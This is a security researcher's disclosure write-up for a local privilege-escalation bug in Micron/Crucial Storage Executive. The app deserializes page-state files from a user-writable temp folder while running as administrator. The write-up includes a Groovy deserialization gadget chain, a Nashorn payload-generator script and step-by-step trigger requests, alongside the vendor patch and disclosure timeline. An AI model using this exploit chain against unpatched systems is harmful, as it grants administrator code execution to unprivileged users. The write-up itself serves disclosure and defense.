# Introduction

Micron Storage Executive/Crucial Storage Executive is the management utility for Crucial/Micron SSDs. It provides a front-end for SSD maintenance, including firmware updates, SMART data, sanitize (secure erase), and so on.

While experimenting with AI-driven security assessments, it was determined that a local unprivileged process can make the elevated application deserialize attacker-controlled data and hand back administrator-level command execution.

TL;DR - The application creates a temporary file that it later deserializes *as an administrator*.

# Credit

- Matthew Lichtenberger
- OpenAI GPT 5.6 Sol (Daybreak Blue)

# CVEs

- [CVE-2026-XXXXXX](CVE-2026-XXXXXX.txt?raw=true) - Micron Storage Executive 11.11.112025.00 stores Wicket page state in a user-writable temp directory and deserializes it without integrity protection, allowing a local unprivileged user to execute arbitrary code at High integrity.

# Walkthrough

## Attack Surface

Version under test was `11.11.112025.00`, installed to `C:\Program Files\Crucial\Crucial Storage Executive`. The launcher manifest is the first hint:

```xml
<requestedExecutionLevel level="requireAdministrator" uiAccess="false" />
```

Everything below runs elevated. The application then starts an embedded Jetty server on loopback and hands the GUI to it. `conf\gui.properties` pins the port:

```
jetty.port=8081
```

A fresh HTTP client with no cookies gets the full UI, the drive inventory, and a session:

```
HTTP/1.1 200 OK
Set-Cookie: JSESSIONID=node0...node0;Path=/
Server: Jetty(9.4.15.v20190215)
```

Behind the scenes, however, the application writes its page state to disk.

## The Vulnerability

Wicket's `DiskDataStore` puts serialized page state under the Jetty temp directory. On Windows that resolves to the *user's* temp folder:

```
%LOCALAPPDATA%\Temp\jetty-localhost-8081-gui.war-_-any-<random>.dir\
    gui-filestore\<hash>\<hash>\<session-id>\data
```

Those directories inherit the user's ACLs, so a medium-integrity process can write them:

```
> icacls .\gui-filestore
TINYDELL\user:(I)(OI)(CI)(F)
```

The `data` file is a concatenation of page windows, each one a raw Java serialization stream:

```
00000000: aced 0005 7400 0367 7569 7372 002c 636f  ....t..guisr.,co
00000010: 6d2e 6d69 6372 6f6e 2e6d 7364 2e67 7569  m.micron.msd.gui
```

`AC ED 00 05` is the Java serialization magic, `74 00 03 67 75 69` is the string `gui` — the Wicket application key that `JavaSerializer` reads before the page object. Each page gets a window in the file, tracked in memory by `PageWindowManager`.

The read side is the part that matters. Decompiling `wicket-core` 8.3.0 shows `DiskDataStore$SessionEntry.loadPage()` handing the bytes straight to a fresh `ObjectInputStream`:

```java
ObjectInputStream ois = new ObjectInputStream(stream);
Map map = (Map)ois.readObject();
```

No integrity tag, no deserialization filter, no version check. Whatever is in that window gets deserialized — in a process running as administrator.

## Caching

The obvious next step is to overwrite the page window and reload it, but a naive attempt at this will fail. Wicket keeps recently used pages in memory, so asking for the page that was modified gets a cached object and the payload bytes are never read.

The proper trigger is to make the application go back to disk. Each session's page store holds windows for multiple pages, and requesting a second page in the same session pushes the first one out of the in-memory cache:

```
SESSION=node0jfc5aru0z6ev16ukmdl7pfkrb5
PAGE0_LEN=30766   PAGE1_OFFSET=30766   FILE_LEN=61532
MAGIC_OFFSETS=0,30766
```

Two windows, each with `AC ED 00 05` headers. Page 0 at offset 0 will now fault to disk on read.

## Deserialization Gadget

Groovy 2.2.1 ships in `lib\groovy-all.jar` and is on the application's classpath, which makes it a convenient gadget source. The chain is a classic one:

```
AnnotationInvocationHandler.readObject()
  -> proxy Map.entrySet()
    -> ConvertedClosure.invokeCustom()
      -> MethodClosure("execute")
        -> ProcessGroovyMethods.execute()
          -> cmd.exe
```

Serializing it is easy if the payload is generated with the same runtime the application uses. The bundled JRE has `jjs`, so a short Nashorn script builds the object graph and writes it out, with the Wicket application key first (Groovy is loaded from a `URLClassLoader` in the real generator; trimmed here for readability):

```javascript
var methodClosure = new MethodClosure("cmd.exe /c whoami /all>C:\\Windows\\proof.txt", "execute");
var convertedClosure = new ConvertedClosure(methodClosure, "entrySet");
var proxyMap = Proxy.newProxyInstance(loader, [Map.class], convertedClosure);
var gadget = AnnotationInvocationHandler.newInstance(Override.class, proxyMap);

var stream = new ObjectOutputStream(new FileOutputStream("payload.bin"));
stream.writeObject("gui");
stream.writeObject(gadget);
stream.close();
```

The result is a 995-byte stream that fits comfortably inside a 30 KB page window. Here's the chain as a picture:

![](chain.svg)

## Exploit

Triggering the exploit is fairly straightforward:

1. Open a fresh session and request `sysinfo` — this creates page 0 and returns the About callback URL for that page.
2. Request `sysinfo` again — this creates page 1 and evicts page 0 from the cache.
3. Overwrite the first `AC ED 00 05` window with the payload, leaving the rest of the file alone.
4. Request the About callback captured in step 1.

```text
http://127.0.0.1:8081/storageexecutive/gui/;jsessionid=<session>.node0?0-1.-headerContainer-aboutPageLink
```

The request returns `200`, and the application rewrites page 0 afterwards, confirming that it loaded and restored the page.

Note that these calls can also be driven through normal UI interaction, via navigating to System Information in the GUI, then to another page.

The payload will run `whoami /all` into `C:\Windows\proof.txt`. The file is created by the elevated process, so it's owned by `BUILTIN\Administrators`:

```
Mandatory Label\High Mandatory Level    Label    S-1-16-12288
```

The shell that fired the request was `S-1-16-8192` (Medium). The same shell would not be able to create a file in `C:\Windows` directly:

```
$ echo test > /c/Windows/proof.txt
bash: /c/Windows/proof.txt: Permission denied
```

The page store is restored byte-for-byte afterwards, with the SHA-256 matching the pre-injection copy, and the application behaves as though nothing untoward hapened (`HTTP 250`, body `MSE ALIVE`). The exploit does not depend on drive operations being triggered... it writes a page window and asks the application to read it.

## Patch

`12.11.112026.00` moves the page store off disk entirely. `GUIWebApplication` now installs an anonymous `IPageManagerProvider` whose `newDataStore()` returns:

```text
org.apache.wicket.pageStore.memory.HttpSessionDataStore
  + org.apache.wicket.pageStore.memory.PageNumberEvictionStrategy
```

Pages are serialized into the HTTP session attribute `page:store:memory`, so there is no user-writable window left to overwrite. The Jetty temp directory is still created, but it stays empty even after several requests in one session.

# Timeline

- **2026-08-30** — Vulnerability validated on `11.11.112025.00` with a working proof of concept.
- **2026-08-30** — Initial report sent to Micron Security. No response.
- **2026-11-11** — `12.11.112026.00` released, moving the page store into the HTTP session.
- **2026-11-26** — Follow-up email sent to Micron Security. No response.
- **2026-11-27** — Regression-tested on `12.11.112026.00`; no longer reproducible.
- **2026-12-08** — Intent-to-publish notice sent to Micron Security. No response.
- **2026-12-15** — CVE ID reserved and CVE requested from MITRE.
- **2026-12-17** — Write-up published.

# Files

- `CVE-2026-XXXXXX.txt` — advisory
- `chain.svg` — attack-chain diagram
